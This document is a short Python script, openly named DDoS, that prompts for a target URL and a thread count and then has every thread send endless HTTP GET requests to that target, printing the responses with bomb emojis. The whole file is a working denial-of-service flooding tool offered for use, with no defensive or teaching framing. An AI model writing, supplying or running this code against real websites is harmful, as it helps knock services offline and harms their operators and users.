import requests
import threading
import time

class DDoS:
    def __init__(self, target, threads):
        self.target = target
        self.threads = threads

    def attack(self):
        while True:
            try:
                response = requests.get(self.target)
                print(f"🔥💣 {response.status_code}")
            except requests.exceptions.RequestException as e:
                print(f"🚫💣 {e}")

    def start(self):
        for _ in range(self.threads):
            t = threading.Thread(target=self.attack)
            t.start()

if __name__ == "__main__":
    target = input("Enter target URL: ")
    threads = int(input("🔪 Enter number of threads: "))
    ddos = DDoS(target, threads)
    ddos.start()
